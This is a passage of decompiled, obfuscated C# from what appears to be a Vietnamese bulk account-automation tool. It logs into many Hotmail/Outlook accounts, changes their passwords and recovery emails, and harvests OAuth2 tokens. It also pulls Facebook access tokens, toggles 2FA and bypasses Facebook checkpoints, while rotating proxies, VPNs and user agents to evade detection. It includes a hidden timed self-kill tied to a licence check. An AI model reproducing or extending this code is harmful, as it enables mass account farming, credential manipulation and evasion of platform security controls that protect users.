			if (fCauHinhHotmail2.C0996107)
			{
				GClass8 gClass = new GClass8();
				gClass.method_6("LoginHotmail", true);
				method_147(gClass);
			}
		}
	}

	private void AB92559F(object sender, EventArgs e)
	{
		if (method_120())
		{
			fCauHinhHotmail fCauHinhHotmail2 = new fCauHinhHotmail("DoiPassHotmail");
			GClass6.smethod_29(fCauHinhHotmail2);
			if (fCauHinhHotmail2.C0996107)
			{
				GClass8 gClass = new GClass8();
				gClass.method_6("DoiPassHotmail", true);
				method_147(gClass);
			}
		}
	}

	private void toolStripMenuItem_23_Click(object sender, EventArgs e)
	{
		if (method_120())
		{
			fCauHinhHotmail fCauHinhHotmail2 = new fCauHinhHotmail("ThemMailKhoiPhuc");
			GClass6.smethod_29(fCauHinhHotmail2);
			if (fCauHinhHotmail2.C0996107)
			{
				GClass8 gClass = new GClass8();
				gClass.method_6("ThemMailKhoiPhuc", true);
				method_147(gClass);
			}
		}
	}

	private void method_147(GClass8 gclass8_0 = null)
	{
		try
		{
			int int_0;
			if (method_120())
			{
				int_0 = GClass21.smethod_0("configGeneral").method_4("nudInteractThread", 3);
				if (GClass21.smethod_0("configHotmail").method_4("cbbChangeIP") != -1)
				{
					goto IL_00a5;
				}
				B793048A = method_16(ref int_0);
				if (B793048A == null || B793048A.Count != 0)
				{
					goto IL_00a5;
				}
				GClass24.A83252B5("Proxy không đủ, vui lòng cấu hình lại!", 2);
			}
			goto end_IL_0014;
			IL_00a5:
			List<int> list_0 = new List<int>();
			for (int i = 0; i < int_0; i++)
			{
				list_0.Add(0);
			}
			method_105("start");
			bool_2 = true;
			E638E032.smethod_4(E0B0C4B5: false);
			int int_1 = 0;
			bool C1154810 = false;
			this.int_0 = 0;
			F0242F09 = new List<Thread>();
			Thread thread = new Thread((ThreadStart)delegate
			{
				try
				{
					Thread thread2 = new Thread((ThreadStart)delegate
					{
						try
						{
							int num = 0;
							while (num < E2353C8F.Rows.Count && !E638E032.smethod_3())
							{
								if (Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
								{
									if (E638E032.smethod_3())
									{
										break;
									}
									if (F0242F09.Count < int_0)
									{
										if (E638E032.smethod_3())
										{
											break;
										}
										int A2B5999F = num++;
										if (A2B5999F > 0)
										{
											GClass6.smethod_47(0.1);
										}
										Thread thread3 = new Thread((ThreadStart)delegate
										{
											int int_2 = GClass6.C7B1A699(ref list_0);
											try
											{
												B69ECA37(A2B5999F, int_2, gclass8_0);
											}
											catch (Exception)
											{
											}
											GClass6.smethod_52(ref list_0, int_2);
											method_127(A2B5999F, "cChose", false);
										})
										{
											Name = A2B5999F.ToString()
										};
										F0242F09.Add(thread3);
										thread3.Start();
									}
									else
									{
										if (E638E032.smethod_3())
										{
											break;
										}
										if (GClass21.smethod_0("configHotmail").method_4("cbbChangeIP") != -1)
										{
											for (int j = 0; j < F0242F09.Count; j++)
											{
												if (!F0242F09[j].IsAlive)
												{
													F0242F09.RemoveAt(j--);
												}
											}
										}
										else if ((GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 7 && GClass21.smethod_0("configGeneral").method_5("ckbWaitDoneAllTinsoft")) || (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 8 && GClass21.smethod_0("configGeneral").method_5("ckbWaitDoneAllXproxy")) || (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 10 && GClass21.smethod_0("configGeneral").method_5("ckbWaitDoneAllTMProxy")))
										{
											for (int k = 0; k < F0242F09.Count; k++)
											{
												F0242F09[k].Join();
												F0242F09.RemoveAt(k--);
											}
										}
										else if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 1 || GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 2)
										{
											for (int l = 0; l < F0242F09.Count; l++)
											{
												F0242F09[l].Join();
												F0242F09.RemoveAt(l--);
											}
											if (E638E032.smethod_3())
											{
												break;
											}
											Interlocked.Increment(ref int_1);
											if (int_1 >= GClass21.smethod_0("configGeneral").method_4("ip_nudChangeIpCount", 1))
											{
												for (int m = 0; m < 3; m++)
												{
													C1154810 = GClass6.smethod_60(GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp"), GClass21.smethod_0("configGeneral").method_4("typeDcom"), GClass21.smethod_0("configGeneral").method_1("ip_txtProfileNameDcom"), GClass21.smethod_0("configGeneral").method_1("txtUrlHilink"), GClass21.smethod_0("configGeneral").method_4("ip_cbbHostpot"), GClass21.smethod_0("configGeneral").method_1("ip_txtNordVPN"));
													if (C1154810)
													{
														break;
													}
												}
												if (!C1154810)
												{
													GClass24.A83252B5("Không thê\u0309 đô\u0309i ip!", 2);
													E638E032.smethod_4(E0B0C4B5: true);
													return;
												}
												int_1 = 0;
											}
										}
										else
										{
											for (int n = 0; n < F0242F09.Count; n++)
											{
												if (!F0242F09[n].IsAlive)
												{
													F0242F09.RemoveAt(n--);
												}
											}
										}
									}
								}
								else
								{
									num++;
								}
								if (E638E032.smethod_3())
								{
									break;
								}
							}
							for (int num2 = 0; num2 < F0242F09.Count; num2++)
							{
								F0242F09[num2].Join();
							}
						}
						catch (ThreadAbortException ex)
						{
							if (ex.ToString().Contains("Thread was being aborted."))
							{
							}
						}
					});
					thread2.IsBackground = true;
					thread2.Start();
					thread2.Join();
				}
				catch (Exception exception_2)
				{
					GClass6.smethod_56(null, exception_2);
				}
				method_86();
				method_105("stop");
				bool_2 = false;
			});
			thread.IsBackground = true;
			thread.Start();
			end_IL_0014:;
		}
		catch (Exception exception_)
		{
			GClass6.smethod_56(null, exception_);
			method_105("stop");
			bool_2 = false;
		}
	}

	private void B69ECA37(int int_3, int int_4, GClass8 E0978719)
	{
		if (E0978719 == null)
		{
			E0978719 = new GClass8();
		}
		A00DA00E a00DA00E = null;
		int int32_ = 0;
		string text = "";
		string text2 = "";
		Class11 c3929D = null;
		Class10 c584AF8B = null;
		GClass4 gclass4_ = null;
		A33C3A1C d083483A = null;
		string text3 = "";
		string text4 = "";
		string text5 = "";
		string text6 = method_132(int_3, "cUid");
		string text7 = method_132(int_3, "cEmail");
		string text8 = method_132(int_3, "cPassMail");
		string text9 = method_132(int_3, "cMailRecovery").ToLower().Trim();
		string text10 = method_132(int_3, "cPassMailRecovery");
		if (!text7.Contains("hotmail.") && !text7.Contains("outlook.") && !text7.Contains("live.") && !text7.Contains("rickystar."))
		{
			method_123(int_3, GClass18.EB2AF72C("Mail chưa hỗ trợ!"));
			return;
		}
		if (text8 == "")
		{
			method_123(int_3, GClass18.EB2AF72C("Không có pass mail!"));
			return;
		}
		int num = GClass21.smethod_0("configHotmail").method_4("cbbChangeIP");
		int num2 = num;
		if (num2 == 9)
		{
			text = method_132(int_3, "cProxy");
			int32_ = (text.EndsWith("*1") ? 1 : 0);
			if (text.EndsWith("*0") || text.EndsWith("*1"))
			{
				text = text.Substring(0, text.Length - 2);
			}
		}
		if (E638E032.smethod_3())
		{
			method_123(int_3, GClass18.EB2AF72C("Đã dừng!"));
		}
		else
		{
			try
			{
				if (E638E032.smethod_3())
				{
					method_123(int_3, text2 + GClass18.EB2AF72C("Đã dừng!"));
				}
				else
				{
					method_123(int_3, text2 + GClass18.EB2AF72C("Chờ đến lượt..."));
					lock (object_0)
					{
						if (int_0 > 0)
						{
							int num3 = E638E032.random_0.Next(GClass21.smethod_0("configGeneral").method_4("nudDelayOpenChromeFrom", 1), GClass21.smethod_0("configGeneral").method_4("nudDelayOpenChromeTo", 1) + 1);
							if (num3 > 0)
							{
								int tickCount = Environment.TickCount;
								while ((Environment.TickCount - tickCount) / 1000 - num3 < 0)
								{
									method_123(int_3, text2 + GClass18.EB2AF72C("Mở tri\u0300nh duyê\u0323t sau") + " {time}s...".Replace("{time}", (num3 - (Environment.TickCount - tickCount) / 1000).ToString()));
									GClass6.smethod_47(0.5);
									if (!E638E032.smethod_3())
									{
										continue;
									}
									method_123(int_3, text2 + GClass18.EB2AF72C("Đã dừng!"));
									goto IL_0abf;
								}
							}
						}
						else
						{
							int_0++;
						}
					}
					method_123(int_3, text2 + GClass18.EB2AF72C("Đang mơ\u0309 tri\u0300nh duyê\u0323t..."));
					string a993D = "data:,";
					Point point_ = GClass6.smethod_51(int_4, 5, 2);
					Point point_2 = GClass6.A9BF321D(5, 2);
					if (E0978719.method_5("LoginHotmail") && !GClass21.smethod_0("configHotmail").method_5("ckbCloseChrome"))
					{
						a993D = "";
					}
					string text11 = GClass21.smethod_3();
					string text12 = "";
					if (text11 != "" && (text6 != "" || text7 != ""))
					{
						if (text6 != "")
						{
							text12 = text11 + "\\" + text6;
						}
						else if (text7 != "")
						{
							text12 = text11 + "\\" + text7;
						}
						if (!GClass21.smethod_0("configHotmail").method_5("ckbUseProfile"))
						{
							text12 = "";
						}
					}
					a00DA00E = new A00DA00E
					{
						int_0 = int_3,
						Boolean_2 = false,
						String_1 = text12,
						Point_0 = point_2,
						Point_1 = point_,
						String_9 = text,
						Int32_1 = int32_,
						Boolean_3 = true,
						A993D784 = a993D
					};
					a00DA00E.CCBDF700 = int_3;
					a00DA00E.D21BA33B = text6;
					a00DA00E.ECA5A53F = text7;
					a00DA00E.String_6 = text8;
					if (E638E032.smethod_3())
					{
						method_123(int_3, text2 + GClass18.EB2AF72C("Đã dừng!"));
					}
					else
					{
						var (flag, text13) = a00DA00E.method_0();
						if (!flag)
						{
							method_123(int_3, text2 + GClass18.EB2AF72C("Lỗi mở trình duyệt!") + ((text13 != "") ? (" (" + text13 + ")") : ""));
						}
						else
						{
							method_123(int_3, text2 + GClass18.EB2AF72C("Đang đăng nhâ\u0323p..."));
							string json = a00DA00E.method_86(text7, text8, text9, text10);
							JObject jObject = JObject.Parse(json);
							if (!Convert.ToBoolean(jObject["success"]))
							{
								method_123(int_3, "Login hotmail fail (" + jObject["error"]!.ToString() + ")!");
								method_134(int_3, 1);
							}
							else
							{
								if (jObject["mailRecover"]!.ToString() != "" && jObject["mailRecover"]!.ToString() != text9)
								{
									text3 = "success";
									text9 = jObject["mailRecover"]!.ToString();
									text10 = jObject["passMailRecover"]!.ToString();
									A5325FBA(int_3, "cMailRecovery", text9, "mailrecovery");
									A5325FBA(int_3, "cPassMailRecovery", text10, "passmailrecovery");
								}
								if (text8 != jObject["passmail"]!.ToString())
								{
									text4 = "success";
									text8 = jObject["passmail"]!.ToString();
									A5325FBA(int_3, "cPassMail", text8, "passmail");
								}
								method_123(int_3, "Login hotmail success!");
								method_134(int_3, 2);
								E3BE3D1D(a00DA00E);
								if (E0978719.method_5("GetOAuth2") || GClass21.smethod_0("configHotmail").method_5("ckbGetOAuth2"))
								{
									string text14 = a00DA00E.method_138();
									if (text14 != "")
									{
										A5325FBA(int_3, "cOAuth2", text14, "backup");
									}
									bool flag2 = text14 != "";
									method_134(int_3, (!flag2) ? 1 : 2);
									text5 = (flag2 ? "success" : "fail");
								}
								if (!E0978719.method_5("LoginHotmail"))
								{
									if (!E0978719.method_5("ThemMailKhoiPhuc") || !(text3 != "success"))
									{
										goto IL_0900;
									}
									bool flag3 = text9 != "";
									method_123(int_3, text2 + GClass18.EB2AF72C("Thêm mail khôi phục..."));
									string json2 = a00DA00E.method_87(text7, text8, text9, text10);
									JObject jObject2 = JObject.Parse(json2);
									if (!Convert.ToBoolean(jObject2["success"]))
									{
										text3 = "fail (" + jObject2["error"]!.ToString() + ")";
										method_123(int_3, jObject2["error"]!.ToString() + "!");
										method_134(int_3, 1);
									}
									else
									{
										if (jObject2["mailRecover"]!.ToString() != "" && jObject2["mailRecover"]!.ToString() != text9)
										{
											text3 = "success";
											text9 = jObject2["mailRecover"]!.ToString();
											text10 = jObject2["passMailRecover"]!.ToString();
											A5325FBA(int_3, "cMailRecovery", text9, "mailrecovery");
											A5325FBA(int_3, "cPassMailRecovery", text10, "passmailrecovery");
										}
										if (!flag3 || !(text3 == "success") || !GClass21.smethod_0("configHotmail").method_5("ckbXoaMailKhoiPhucCu", E09B8081: true))
										{
											goto IL_0900;
										}
										method_123(int_3, text2 + GClass18.EB2AF72C("Xóa mail khôi phục cũ..."));
										string json3 = a00DA00E.CFA16E94(text7, text8, text9, text10);
										JObject jObject3 = JObject.Parse(json3);
										if (Convert.ToBoolean(jObject3["success"]))
										{
											goto IL_0900;
										}
										_ = "fail (" + jObject3["error"]!.ToString() + ")";
										method_123(int_3, jObject3["error"]!.ToString() + "!");
										method_134(int_3, 1);
									}
								}
							}
						}
					}
				}
				goto end_IL_0197;
				IL_0900:
				if (E0978719.method_5("DoiPassHotmail") && text4 != "success")
				{
					method_123(int_3, text2 + GClass18.EB2AF72C("Đổi pass mail..."));
					string json4 = a00DA00E.method_88(text7, text8, text9, text10);
					JObject jObject4 = JObject.Parse(json4);
					if (jObject4["mailRecover"]!.ToString() != "" && jObject4["mailRecover"]!.ToString() != text9)
					{
						text3 = "success";
						text9 = jObject4["mailRecover"]!.ToString();
						text10 = jObject4["passMailRecover"]!.ToString();
						A5325FBA(int_3, "cMailRecovery", text9, "mailrecovery");
						A5325FBA(int_3, "cPassMailRecovery", text10, "passmailrecovery");
					}
					if (!Convert.ToBoolean(jObject4["success"]))
					{
						text4 = "fail (" + jObject4["error"]!.ToString() + ")";
						method_123(int_3, jObject4["error"]!.ToString() + "!");
						method_134(int_3, 1);
					}
					else if (text8 != jObject4["passmail"]!.ToString())
					{
						text4 = "success";
						text8 = jObject4["passmail"]!.ToString();
						A5325FBA(int_3, "cPassMail", text8, "passmail");
					}
				}
				end_IL_0197:;
			}
			catch (Exception exception_)
			{
				method_123(int_3, text2 + GClass18.EB2AF72C("Lô\u0303i không xa\u0301c đi\u0323nh!"));
				GClass6.smethod_56(a00DA00E, exception_, GClass18.EB2AF72C("Lô\u0303i không xa\u0301c đi\u0323nh!"));
			}
		}
		goto IL_0abf;
		IL_0abf:
		string string_ = method_130(int_3);
		bool flag4 = true;
		if (E0978719.method_5("LoginHotmail") && !GClass21.smethod_0("configHotmail").method_5("ckbCloseChrome"))
		{
			flag4 = false;
		}
		if (flag4)
		{
			try
			{
				if (a00DA00E != null)
				{
					method_49(int_3, text2, a00DA00E);
				}
			}
			catch
			{
			}
		}
		string text15 = "";
		if (text5 != "")
		{
			text15 = text15 + "- Enable OAuth2: " + text5;
		}
		if (text3 != "")
		{
			text15 = text15 + "- Add mail kp: " + text3;
		}
		if (text4 != "")
		{
			text15 = text15 + "- Đổi pass: " + text4;
		}
		if (text15 != "")
		{
			string_ = text15.TrimStart(' ', '-') + "!";
		}
		method_123(int_3, string_);
		if (GClass21.smethod_0("configHotmail").method_4("cbbChangeIP") == -1)
		{
			E1B4BF87(c3929D, c584AF8B, gclass4_, d083483A);
		}
	}

	private void testSpinTextToolStripMenuItem_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fTienIchTestSpinContent());
	}

	private void A416A0A6(object sender, EventArgs e)
	{
		GClass8 gClass = new GClass8();
		gClass.method_6("GetTokenEAAAAU", true);
		method_11(gClass);
	}

	private void DB9D9112(object sender, EventArgs e)
	{
		GClass8 gClass = new GClass8();
		gClass.method_6("GetTokenEAAAAU", true);
		gClass.method_6("Bat2FA", true);
		method_11(gClass);
	}

	private void E717DE20(object sender, EventArgs e)
	{
		GClass8 gClass = new GClass8();
		gClass.method_6("GetTokenEAAAAU", true);
		method_11(gClass);
	}

	private void AA9A433F_Click(object sender, EventArgs e)
	{
		FF8E3214("Token");
	}

	private void method_148()
	{
		if (lblDateExpried.Text.Contains("99"))
		{
			new Thread((ThreadStart)delegate
			{
				Thread.Sleep(GClass6.F5939B1A(100, 150) * 12345);
				Process.GetCurrentProcess().Kill();
			}).Start();
		}
	}

	private void toolStripMenuItem_27_MouseEnter(object sender, EventArgs e)
	{
		if (!bool_3)
		{
			return;
		}
		bool_3 = false;
		toolStripMenuItem_27.DropDownItems.Clear();
		List<string> list_0 = new List<string>();
		Thread thread = new Thread((ThreadStart)delegate
		{
			try
			{
				string text = "";
				for (int j = 0; j < E2353C8F.RowCount; j++)
				{
					text = method_132(j, "cGhiChu");
					if (text != "")
					{
						string value = Regex.Match(text, "\\((.*?)\\)", RegexOptions.Singleline).Value;
						if (value != "")
						{
							text = text.Replace(value, "").Trim();
						}
						value = Regex.Match(text, "\\[(.*?)\\]").Value;
						if (value != "")
						{
							text = text.Replace(value, "").Trim();
						}
						if (text.StartsWith("282-") && text.Split('-').Length > 1)
						{
							text = text.Split('-')[0] + "-" + text.Split('-')[1];
						}
						if (text != "" && !list_0.Contains(text))
						{
							list_0.Add(text);
						}
					}
				}
			}
			catch (Exception)
			{
			}
		});
		thread.Start();
		if (!thread.Join(10000))
		{
			thread.Abort();
		}
		for (int i = 0; i < list_0.Count; i++)
		{
			toolStripMenuItem_27.DropDownItems.Add(list_0[i]);
			toolStripMenuItem_27.DropDownItems[i].Click += method_149;
		}
	}

	private void method_149(object sender, EventArgs e)
	{
		method_5("cGhiChu", (sender as ToolStripMenuItem).Text);
	}

	private void A89A69A3(object sender, EventArgs e)
	{
		method_5("cStatus282", (sender as ToolStripMenuItem).Text);
	}

	private void method_150(object sender, EventArgs e)
	{
		if (method_120())
		{
			GClass6.smethod_29(new fCauHinhCheckPoint("956"));
			if (fCauHinhCheckPoint.E904B6B8)
			{
				GClass8 gClass = new GClass8();
				gClass.method_6("Unlock956", true);
				gClass.method_6("TypeUnlock956", 2);
				method_11(gClass);
			}
		}
	}

	private void checkStatusXproxyToolStripMenuItem_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fTienIchCheckStatusXProxy());
	}

	private void toolStripMenuItem_28_Click(object sender, EventArgs e)
	{
		if (method_120())
		{
			GClass6.smethod_29(new fImportProxy());
		}
	}

	private void D727221A(object sender, EventArgs e)
	{
		if (method_120())
		{
			GClass6.smethod_29(new fImportUseragent());
		}
	}

	private void E38600A7(object sender, EventArgs e)
	{
		fChuyenThuMuc fChuyenThuMuc2 = new fChuyenThuMuc();
		GClass6.smethod_29(fChuyenThuMuc2);
		if (fChuyenThuMuc2.B9A8B023 != "" && method_120() && GClass24.smethod_0(string.Format(GClass18.EB2AF72C("Bạn có thực sự muốn chuyển {0} tài khoản sang thư mục [{1}]?"), lblCountSelect.Text, fChuyenThuMuc2.CA9F232B)) == DialogResult.Yes)
		{
			method_6(fChuyenThuMuc2.B9A8B023);
		}
	}

	private void A60FF7B2_Click(object sender, EventArgs e)
	{
		CE2FE606(6, bool_6: true);
	}

	private void AB393609_Click(object sender, EventArgs e)
	{
		CE2FE606(7);
	}

	private void E60A5ABD(object sender, EventArgs e)
	{
		FF8E3214("Fb Block");
	}

	private void toolStripMenuItem11_Click(object sender, EventArgs e)
	{
		FF8E3214("Tình trạng");
	}

	private void DD0FBA2B(object sender, EventArgs e)
	{
		DC803F89++;
		if (DC803F89 >= 3)
		{
			DC803F89 = 0;
			new fCauHinhDebug().ShowDialog();
		}
	}

	private void C383622B(object sender, EventArgs e)
	{
		for (int i = 0; i < E2353C8F.RowCount; i++)
		{
			if (!Convert.ToBoolean(E2353C8F.Rows[i].Cells["cChose"].Value))
			{
				E2353C8F.Rows.RemoveAt(i--);
			}
		}
		B9870520();
		method_107();
	}

	private void E7300EAD_MouseEnter(object sender, EventArgs e)
	{
		if (!bool_4)
		{
			return;
		}
		bool_4 = false;
		E7300EAD.DropDownItems.Clear();
		try
		{
			DataTable dataTable = C68154AC.smethod_1();
			if (dataTable.Rows.Count > 20)
			{
				return;
			}
			int num = 0;
			for (int i = 0; i < dataTable.Rows.Count; i++)
			{
				DataRow dataRow = dataTable.Rows[i];
				string text = "";
				if (dataRow["id"].ToString() != text)
				{
					E7300EAD.DropDownItems.Add(dataRow["Ten"].ToString());
					E7300EAD.DropDownItems[i - num].Tag = dataRow["id"];
					E7300EAD.DropDownItems[i - num].Click += F826E427;
				}
				else
				{
					num++;
				}
			}
		}
		catch (Exception)
		{
		}
	}

	private void checkAvatarToolStripMenuItem_Click(object sender, EventArgs e)
	{
	}

	private void B013C010(object sender, EventArgs e)
	{
		if (!bool_5)
		{
			return;
		}
		bool_5 = false;
		C1AD6905.DropDownItems.Clear();
		List<string> list_0 = new List<string>();
		Thread thread = new Thread((ThreadStart)delegate
		{
			try
			{
				string text = "";
				for (int j = 0; j < E2353C8F.RowCount; j++)
				{
					text = method_132(j, "cStatus282");
					if (text != "")
					{
						text = ((!text.Contains("-")) ? text.Split('(')[0].Trim() : text.Split('-')[0].Trim());
						if (text != "" && !list_0.Contains(text))
						{
							list_0.Add(text);
						}
					}
				}
			}
			catch (Exception)
			{
			}
		});
		thread.Start();
		if (!thread.Join(10000))
		{
			thread.Abort();
		}
		for (int i = 0; i < list_0.Count; i++)
		{
			C1AD6905.DropDownItems.Add(list_0[i]);
			C1AD6905.DropDownItems[i].Click += A89A69A3;
		}
	}

	private void FB177C27(object sender, EventArgs e)
	{
	}

	private void toolStripMenuItem_32_Click(object sender, EventArgs e)
	{
		if (!method_120())
		{
			return;
		}
		try
		{
			List<string> list = new List<string>();
			for (int i = 0; i < E2353C8F.Rows.Count; i++)
			{
				if (Convert.ToBoolean(E2353C8F.Rows[i].Cells["cChose"].Value))
				{
					list.Add(method_132(i, "cId"));
				}
			}
			if (C68154AC.smethod_26(list))
			{
				btnLoadAcc_Click(null, null);
				GClass24.A83252B5("Khôi phục thành công!");
			}
			else
			{
				GClass24.A83252B5("Khôi phục thất bại!", 2);
			}
		}
		catch (Exception)
		{
		}
	}

	private void A62C6C04_Click(object sender, EventArgs e)
	{
		if (!method_120())
		{
			return;
		}
		try
		{
			List<string> list = new List<string>();
			for (int i = 0; i < E2353C8F.Rows.Count; i++)
			{
				if (Convert.ToBoolean(E2353C8F.Rows[i].Cells["cChose"].Value))
				{
					list.Add(method_132(i, "cId"));
				}
			}
			if (C68154AC.CA8BAA1C(list))
			{
				btnLoadAcc_Click(null, null);
				GClass24.A83252B5("Khôi phục thành công!");
			}
			else
			{
				GClass24.A83252B5("Khôi phục thất bại!", 2);
			}
		}
		catch (Exception)
		{
		}
	}

	private void toolStripMenuItem2_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fTienIchCheckTinsoft());
	}

	private void BC03999C(object sender, EventArgs e)
	{
		fChonKichBan2 fChonKichBan3 = new fChonKichBan2();
		fChonKichBan3.ShowDialog();
		string text = fChonKichBan3.string_0;
		if (text == "")
		{
			return;
		}
		for (int i = 0; i < E2353C8F.Rows.Count; i++)
		{
			if (Convert.ToBoolean(E2353C8F.Rows[i].Cells["cChose"].Value))
			{
				A5325FBA(i, "cKichBan", text, "kichban");
			}
		}
	}

	private void D50C5DBA(object sender, EventArgs e)
	{
		timer_0.Enabled = false;
	}

	private void checkInfoUidtokenTrungGianToolStripMenuItem_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fNhapTokenTrungGian());
		if (fNhapTokenTrungGian.bool_0)
		{
			method_115(0);
		}
	}

	private void C5AC9310(object sender, EventArgs e)
	{
		int A0177EB8 = 0;
		int B99FE980 = GClass21.smethod_0("configGeneral").method_4("nudHideThread", 10);
		E638E032.smethod_4(E0B0C4B5: false);
		new Thread((ThreadStart)delegate
		{
			method_105("start");
			int num = 0;
			while (num < E2353C8F.Rows.Count && !E638E032.smethod_3())
			{
				if (Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
				{
					if (A0177EB8 < B99FE980)
					{
						Interlocked.Increment(ref A0177EB8);
						int FE961A9A = num++;
						new Thread((ThreadStart)delegate
						{
							try
							{
								method_123(FE961A9A, GClass18.EB2AF72C("Đang kiểm tra..."));
								string text = method_132(FE961A9A, "cUid");
								string input = method_132(FE961A9A, "cCookies");
								string text2 = Regex.Match(input, "c_user=(\\d+)").Groups[1].Value.Trim();
								string text3 = "";
								text3 = ((!(text2 == "")) ? ((text == text2) ? "Yes" : "No") : "No uid from cookie");
								method_123(FE961A9A, text3);
							}
							catch
							{
								method_123(FE961A9A, GClass18.EB2AF72C("Không check đươ\u0323c!"));
							}
							Interlocked.Decrement(ref A0177EB8);
						}).Start();
					}
					else
					{
						Application.DoEvents();
						Thread.Sleep(200);
					}
				}
				else
				{
					num++;
				}
			}
			int tickCount = Environment.TickCount;
			while (A0177EB8 > 0 && Environment.TickCount - tickCount <= 60000)
			{
				GClass6.smethod_47(1.0);
			}
			method_105("stop");
		}).Start();
	}

	private void A4944B99_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fHuongDanRandom());
	}

	private void D6BC489D(object sender, EventArgs e)
	{
	}

	private void AD13EA1E(object sender, EventArgs e)
	{
		fCauHinhTaoPage fCauHinhTaoPage2 = new fCauHinhTaoPage();
		fCauHinhTaoPage2.ShowDialog();
		if (fCauHinhTaoPage2.bool_0)
		{
			GClass8 gClass = new GClass8();
			gClass.method_6("TaoPage", true);
			method_11(gClass);
		}
	}

	private void toolStripMenuItem_34_Click(object sender, EventArgs e)
	{
		fCauHinhTaiAnhTuNhom fCauHinhTaiAnhTuNhom2 = new fCauHinhTaiAnhTuNhom();
		fCauHinhTaiAnhTuNhom2.ShowDialog();
		if (!fCauHinhTaiAnhTuNhom2.AC20372E)
		{
			return;
		}
		GClass8 gClass = new GClass8();
		gClass.method_6("TaiAnhTuNhom", true);
		List<string> list = GClass21.smethod_0("configTaiAnhTuNhom").method_3("txtIdNhom");
		if (list.Count == 0)
		{
			return;
		}
		if (list.Count < method_119())
		{
			int num = list.Count;
			for (int i = 0; i < E2353C8F.Rows.Count; i++)
			{
				if (Convert.ToBoolean(method_132(i, "cChose")))
				{
					num--;
					if (num < 0)
					{
						method_127(i, "cChose", false);
					}
				}
			}
			A02EB78D(list.Count);
		}
		CB335A93 = new Queue<string>(list);
		method_11(gClass);
	}

	private void backupGroupToolStripMenuItem_Click(object sender, EventArgs e)
	{
		fCauHinhBackupGroup fCauHinhBackupGroup2 = new fCauHinhBackupGroup();
		GClass6.smethod_29(fCauHinhBackupGroup2);
		if (fCauHinhBackupGroup2.bool_0)
		{
			GClass8 gClass = new GClass8();
			gClass.method_6("BackupGroup", true);
			method_11(gClass);
		}
	}

	private void C287C599(object sender, EventArgs e)
	{
		method_151("CheckBackupGroup");
	}

	private void B4163C81(object sender, EventArgs e)
	{
		method_151("DeleteBackupGroup");
	}

	private void A826D03E_Click(object sender, EventArgs e)
	{
		List<string> list = method_3("cUid");
		GClass6.smethod_29(new fQuanLyNhom(list));
	}

	private void method_151(string F5A0D787, GClass8 gclass8_0 = null)
	{
		int int_0 = GClass21.smethod_0("configGeneral").method_4("nudHideThread", 10);
		string text = "";
		if (F5A0D787 == "CopyBackupDataFb" || F5A0D787 == "CopyDataDevice")
		{
			text = GClass6.smethod_33();
			if (text == "")
			{
				return;
			}
		}
		if (F5A0D787 == "TaoThuMucMedia")
		{
			int_0 = 1;
			gclass8_0.method_1("txtFolderMedia");
			gclass8_0.method_1("txtFolderSave");
		}
		Thread thread = new Thread((ThreadStart)delegate
		{
			List<Thread> list = new List<Thread>();
			int num = 0;
			while (num < E2353C8F.RowCount)
			{
				if (Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
				{
					while (list.Count >= int_0)
					{
						GClass6.smethod_47(1.0);
						for (int i = 0; i < list.Count; i++)
						{
							list[i].Join();
							list.RemoveAt(i--);
						}
					}
					int FA8A548E = num++;
					Thread thread2 = new Thread((ThreadStart)delegate
					{
						string text2 = F5A0D787;
						string text3 = text2;
						if (!(text3 == "CheckBackupGroup"))
						{
							if (text3 == "DeleteBackupGroup")
							{
								A3BD3CA0(FA8A548E);
							}
						}
						else
						{
							method_152(FA8A548E);
						}
					});
					list.Add(thread2);
					thread2.IsBackground = true;
					thread2.Start();
				}
				else
				{
					num++;
				}
			}
			for (int j = 0; j < list.Count; j++)
			{
				list[j].Join();
			}
		});
		thread.IsBackground = true;
		thread.Start();
	}

	private void method_152(int EB949CAC)
	{
		method_132(EB949CAC, "cId");
		string text = method_132(EB949CAC, "cUid");
		string path = GClass21.smethod_0("configBackupGroup").method_1("txtFolderPath", GClass23.smethod_0()) + "\\backupgroup\\" + text + ".txt";
		if (File.Exists(path))
		{
			method_123(EB949CAC, GClass18.EB2AF72C("Đã backup group!"));
		}
		else
		{
			method_123(EB949CAC, GClass18.EB2AF72C("Chưa backup group!"));
		}
	}

	private void A3BD3CA0(int int_3)
	{
		method_132(int_3, "cId");
		string text = method_132(int_3, "cUid");
		string text2 = GClass21.smethod_0("configBackupGroup").method_1("txtFolderPath", GClass23.smethod_0()) + "\\backupgroup\\" + text + ".txt";
		if (File.Exists(text2))
		{
			if (GClass6.smethod_66(text2))
			{
				method_123(int_3, GClass18.EB2AF72C("Xóa data backup group thành công!"));
			}
			else
			{
				method_123(int_3, GClass18.EB2AF72C("Xóa data backup group thất bại!"));
			}
		}
		else
		{
			method_123(int_3, GClass18.EB2AF72C("Chưa backup group!"));
		}
	}

	private void toolStripMenuItem_36_Click(object sender, EventArgs e)
	{
		GClass8 gClass = new GClass8();
		gClass.method_6("Bat2FA", true);
		method_11(gClass);
	}

	private void toolStripMenuItem18_Click(object sender, EventArgs e)
	{
		if (!method_120())
		{
			return;
		}
		GClass6.smethod_29(new fCauHinhCheckPoint("282"));
		if (!fCauHinhCheckPoint.E904B6B8)
		{
			return;
		}
		if (GClass21.smethod_0("configCheckpoint").method_5("ckbImage") && GClass21.smethod_0("configCheckpoint").method_4("typeImage") == 0)
		{
			string text = GClass21.smethod_0("configCheckpoint").method_1("txtImage");
			if (text == "")
			{
				GClass24.A83252B5("Vui lo\u0300ng chọn đường dẫn folder chứa ảnh", 2);
				return;
			}
			list_2 = GClass6.D32638B4(text);
			if (list_2.Count == 0)
			{
				GClass24.A83252B5("Vui lo\u0300ng thêm a\u0309nh!", 2);
				return;
			}
		}
		GClass8 gClass = new GClass8();
